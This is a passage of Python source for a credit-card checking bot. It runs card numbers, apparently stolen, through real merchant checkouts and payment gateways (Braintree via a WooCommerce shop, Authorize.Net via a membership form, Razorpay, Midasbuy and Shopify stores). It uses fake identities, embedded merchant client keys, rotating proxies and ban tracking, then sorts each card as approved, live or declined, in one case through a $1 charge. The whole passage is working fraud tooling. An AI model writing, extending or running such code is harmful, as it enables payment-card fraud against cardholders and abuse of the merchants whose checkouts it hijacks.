                      f'&_wp_http_referer=%2Fmy-account%2F&login=Log+in')
        s.post('https://unclejimswormfarm.com/my-account/', data=login_data,
               headers={'Content-Type': 'application/x-www-form-urlencoded', 'User-Agent': ua})
        resp = s.get('https://unclejimswormfarm.com/my-account/add-payment-method/', headers={'User-Agent': ua})
        payment_nonce = re.search(r'name="woocommerce-add-payment-method-nonce" value="(.*?)"', resp.text).group(1)
        b_token_enc = re.search(r'var wc_braintree_client_token = \["(.*?)"\];', resp.text).group(1)
        b_token = base64.b64decode(b_token_enc).decode()
        auth_fingerprint = re.search(r'"authorizationFingerprint":"(.*?)"', b_token).group(1)
        merchant_id = re.search(r'merchantId":"(.*?)"', b_token).group(1)
        gql_data = {
            "query": "mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) { tokenizeCreditCard(input: $input) { token } }",
            "variables": {"input": {"creditCard": {
                "number": n, "expirationMonth": mm, "expirationYear": yy[-2:], "cvv": cvc,
                "billingAddress": {"postalCode": "10010", "streetAddress": "5875 South Aviation Avenue"}
            }, "options": {"validate": False}}}}
        resp = s.post('https://payments.braintree-api.com/graphql', json=gql_data, headers={
            'Authorization': f'Bearer {auth_fingerprint}',
            'Braintree-Version': '2018-05-10',
            'Content-Type': 'application/json',
            'User-Agent': ua,
        })
        token_m = re.search(r'"token":"(.*?)"', resp.text)
        if not token_m:
            return "Tokenization failed", "ERROR"
        token = token_m.group(1)
        add_data = {
            'payment_method': 'braintree_cc',
            'braintree_cc_nonce_key': token,
            'braintree_cc_device_data': '',
            'braintree_cc_3ds_nonce_key': '',
            'braintree_cc_config_data': f'{{"environment":"production","merchantId":"{merchant_id}"}}',
            'woocommerce-add-payment-method-nonce': payment_nonce,
            '_wp_http_referer': '/my-account/add-payment-method/',
            'woocommerce_add_payment_method': '1',
        }
        resp = s.post('https://unclejimswormfarm.com/my-account/add-payment-method/', data=add_data,
                      headers={'Content-Type': 'application/x-www-form-urlencoded', 'User-Agent': ua})
        if "Payment method successfully added" in resp.text or "New payment method added" in resp.text:
            return "Card added (Auth OK)", "APPROVED"
        if "woocommerce-error" in resp.text:
            err = re.search(r'<ul class="woocommerce-error">\s*<li>\s*(.*?)\s*</li>', resp.text, re.DOTALL)
            reason = err.group(1).strip() if err else "Declined"
            return f"DECLINED: {reason}", "DECLINED"
        return "Unknown response", "ERROR"
    except Exception as e:
        return f"Braintree error: {str(e)[:80]}", "ERROR"
    finally:
        if s is not None:
            try:
                s.close()
            except Exception:
                pass


# ============================================================================
# AUTHORIZE.NET
# ============================================================================
@with_retries(max_attempts=2)
def check_authorize_net(cc: str, proxy: Optional[str] = None) -> Tuple[str, str]:
    parts = cc.strip().split("|")
    if len(parts) != 4:
        return "Invalid card format", "ERROR"
    n, mm, yy, cvc = parts
    mm = mm.zfill(2)
    if "20" in yy:
        yy = yy.split("20")[1]
    ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
    proxy_url = normalise_proxy(proxy)
    if not proxy_url:
        return "Authorize.Net: no proxy available", "ERROR"
    s = httpx.Client(proxies=proxy_url, verify=False, timeout=30.0)
    try:
        token_url = 'https://api2.authorize.net/xml/v1/request.api'
        token_data = {"securePaymentContainerRequest": {"merchantAuthentication": {
            "name": "3q85aDr4SN9t",
            "clientKey": "224BvW2FU79Fuzx86cxGMFpsdU3Bc7cqA9cvx64u6XXD5y6qTFmhFEHGF8Dhu6tC"
        }, "data": {"type": "TOKEN", "id": "da6eaa1f-2da0-9a00-ad1b-b9ff572a19a4",
                    "token": {"cardNumber": n, "expirationDate": f"20{yy}-{mm}",
                              "cardCode": cvc, "zip": "58104", "fullName": "Mr perfect"}}}}
        resp = s.post(token_url, json=token_data, headers={
            'Accept': '*/*', 'Content-Type': 'application/json',
            'Origin': 'https://www.bomaphila.com', 'User-Agent': ua})
        token = resp.json().get('opaqueData', {}).get('dataValue')
        if not token:
            return "Tokenization failed", "ERROR"
        form_resp = s.get('https://api.membershipworks.com/v2/form?ttl=Invoices',
                          headers={'accept': 'application/json', 'user-agent': ua, 'x-org': '29723'})
        form_id = form_resp.json().get('fid')
        if not form_id:
            return "Form ID not found", "ERROR"
        checkout_url = f'https://api.membershipworks.com/v2/form/{form_id}/checkout'
        fields = {
            'nam': 'Mr perfect', 'xni': 'Mr perfect', 'eml': 'mrperfectxyct@gmail.com',
            'phn': '06534235789', 'xin': '3453452q', 'xvn': '43523452',
            'crd[nam]': 'Mr perfect ', 'crd[ad1]': '145 Marco street',
            'crd[cot]': 'Cass County', 'crd[sta]': 'ND', 'crd[con]': 'US',
            'crd[zip]': '58104', 'crd[cit]': 'Fargo', 'crd[loc][0]': '-96.8054856',
            'crd[loc][1]': '46.8213838', 'crd[tok]': token, 'sum': '100',
            'itm[0][_id]': '63b85320ab1e2e42be3eab83', 'itm[0][amt]': '100', 'itm[0][qty]': '1',
        }
        boundary = '----WebKitFormBoundaryz7wbnClCdUKdtQ5n'
        body = ''
        for name, value in fields.items():
            body += f'--{boundary}\r\nContent-Disposition: form-data; name="{name}"\r\n\r\n{value}\r\n'
        body += f'--{boundary}--\r\n'
        resp = s.post(checkout_url, data=body.encode('utf-8'), headers={
            'accept': 'application/json',
            'content-type': f'multipart/form-data; boundary={boundary}',
            'origin': 'https://www.bomaphila.com', 'referer': 'https://www.bomaphila.com/',
            'user-agent': ua, 'x-org': '29723'})
        result = resp.text.lower()
        if 'approved' in result or 'success' in result:
            return "CHARGE $1.00", "APPROVED"
        if 'insufficient' in result:
            return "INSUFFICIENT FUNDS", "DECLINED"
        if 'declined' in result:
            return "DECLINED", "DECLINED"
        return f"Unknown response: {resp.text[:50]}", "ERROR"
    except Exception as e:
        return f"Authorize.Net error: {str(e)[:80]}", "ERROR"
    finally:
        try:
            s.close()
        except Exception:
            pass


# ============================================================================
# RAZORPAY — proxy mandatory
# ============================================================================
def check_razorpay(cc: str, proxy: Optional[str] = None,
                   site: Optional[str] = None,
                   all_proxies: Optional[List[str]] = None,
                   max_attempts: int = 2) -> Tuple[str, str]:
    if not site:
        return "No site provided. Use /addrz to add sites and /mrz for mass check.", "ERROR"
    site_id = hashlib.md5(site.encode()).hexdigest()[:5]

    max_attempts = max(1, int(max_attempts))
    proxies_pool = _ensure_proxy_pool(all_proxies, proxy)
    if not proxies_pool:
        return f"Razorpay: no proxy available [ID: {site_id}]", "ERROR"

    pool_size = len(proxies_pool)
    ban_429   = _proxy_ban_time_for_pool(pool_size, PROXY_BAN_429_CEILING)
    ban_dead  = _proxy_ban_time_for_pool(pool_size, PROXY_BAN_DEAD_CEILING)

    cur_proxy = proxy if proxy in proxies_pool else None
    last_error = None

    for attempt in range(max_attempts):
        if cur_proxy is None or _proxy_banned(cur_proxy):
            cur_proxy = _ensure_proxy(proxies_pool)
        if cur_proxy is None:
            return f"Razorpay: no proxy available [ID: {site_id}]", "ERROR"

        params = {'cc': cc, 'site': site, 'proxy': cur_proxy}
        headers = {"X-API-Key": RAZORPAY_API_KEY}

        try:
            resp = _HTTP_API.get(RAZORPAY_API_URL, params=params, headers=headers,
                                 timeout=httpx.Timeout(60.0, connect=15.0))
            if resp.status_code != 200:
                last_error = (f"API error (HTTP {resp.status_code}) [ID: {site_id}]", "ERROR")
                cur_proxy = None
                continue
            data = resp.json()
            if 'error' in data:
                msg = f"Error: {data['error']} [ID: {site_id}]"
                cls = _classify(msg)
                if cls == 'RATE_LIMIT' and cur_proxy:
                    _ban_proxy(cur_proxy, ban_429)
                    cur_proxy = None
                    last_error = (msg, "ERROR")
                    continue
                if cls in ('DEAD_PROXY', 'SERVICE_ERR') and cur_proxy:
                    _ban_proxy(cur_proxy, ban_dead)
                    cur_proxy = None
                    last_error = (msg, "ERROR")
                    continue
                return msg, "ERROR"

            status = data.get('status')
            response = data.get('response', '')
            if status in ('approved', 'charged'):
                return f"APPROVED – {response} [ID: {site_id}]", "APPROVED"
            if status == 'declined':
                return f"DECLINED – {response} [ID: {site_id}]", "DECLINED"
            last_error = (f"Unknown – {response} [ID: {site_id}]", "ERROR")
        except httpx.ConnectError:
            if cur_proxy:
                _ban_proxy(cur_proxy, ban_dead)
            cur_proxy = None
            last_error = (f"Razorpay API unreachable [ID: {site_id}]", "ERROR")
        except httpx.TimeoutException:
            if cur_proxy:
                _ban_proxy(cur_proxy, ban_dead)
            cur_proxy = None
            last_error = (f"Razorpay timeout (60s) [ID: {site_id}]", "ERROR")
        except Exception as e:
            last_error = (f"Razorpay API error: {str(e)[:40]} [ID: {site_id}]", "ERROR")
            cur_proxy = None

    return last_error or (f"Razorpay: no attempt succeeded [ID: {site_id}]", "ERROR")


check_razorpay_api = check_razorpay


# ============================================================================
# MIDASBUY
# ============================================================================
@with_retries(max_attempts=2)
def check_midasbuy(cc: str, proxy: Optional[str] = None) -> Tuple[str, str]:
    if not proxy:
        return "Midasbuy: no proxy available", "ERROR"
    try:
        params = {'cc': cc, 'proxy': proxy}
        resp = _HTTP_API.get(MIDASBUY_API, params=params,
                             timeout=httpx.Timeout(60.0, connect=15.0))
        resp.raise_for_status()
        data = resp.json()
        if 'response' in data:
            inner = data['response']
            result = inner.get('result', None)
            msg = inner.get('message', 'unknown')
            if result == 0 or 'success' in msg.lower() or 'approved' in msg.lower():
                return f"APPROVED – {msg}", "APPROVED"
            if '3d' in msg.lower() or 'otp' in msg.lower() or 'action' in msg.lower():
                return f"LIVE (3DS Required) – {msg}", "DECLINED"
            if 'insufficient' in msg.lower():
                return f"LIVE (Insufficient) – {msg}", "DECLINED"
            return f"DECLINED – {msg}", "DECLINED"
        return f"Unknown response: {json.dumps(data)[:100]}", "ERROR"
    except Exception as e:
        return f"Midasbuy Error: {str(e)[:60]}", "ERROR"


# ============================================================================
# ALIASES
# ============================================================================
check_stripe_api     = check_stripe_charge
check_b3_auth        = check_stripe_auth
check_vbv            = check_vbv_lookup
check_braintree      = check_braintree_api
check_razor          = check_razorpay
check_midas          = check_midasbuy
check_rz             = check_razorpay
check_stripe5        = check_stripe_charge


def shopify_check(cc: str, proxy: Optional[str] = None) -> Tuple[str, str]:
    FALLBACK_SITES = [
        "https://bb73c3-5.myshopify.com",
        "https://travelerchoicetravelware.myshopify.com",
    ]
    site = random.choice(FALLBACK_SITES)
    resp = check_shopify_api(site, cc, proxy)
    return process_shopify_api_response(resp)[:2]


check_chaos          = shopify_check
check_adyen          = shopify_check
check_app_auth       = shopify_check
check_stripe_onyx    = check_stripe_auth
check_arcenus        = shopify_check
check_stripe_working = check_stripe_auth
check_payflow        = shopify_check
check_random         = shopify_check
check_shopify_onyx   = shopify_check
check_skrill         = shopify_check
check_random_stripe  = check_stripe_auth
check_payu           = shopify_check
check_sk_gateway     = shopify_check


# ============================================================================
# BAN-STATE INSPECTORS
# ============================================================================
def proxy_ban_count() -> int:
    with _BAN_LOCK:
        now = time.time()
        return sum(1 for t in _PROXY_BAN.values() if t > now)


def site_ban_count() -> int:
    with _BAN_LOCK:
        now = time.time()
        return sum(1 for t in _SITE_BAN.values() if t > now)


def banned_proxy_snapshot() -> Dict[str, float]:
    with _BAN_LOCK:
        now = time.time()
        return {p: t - now for p, t in _PROXY_BAN.items() if t > now}
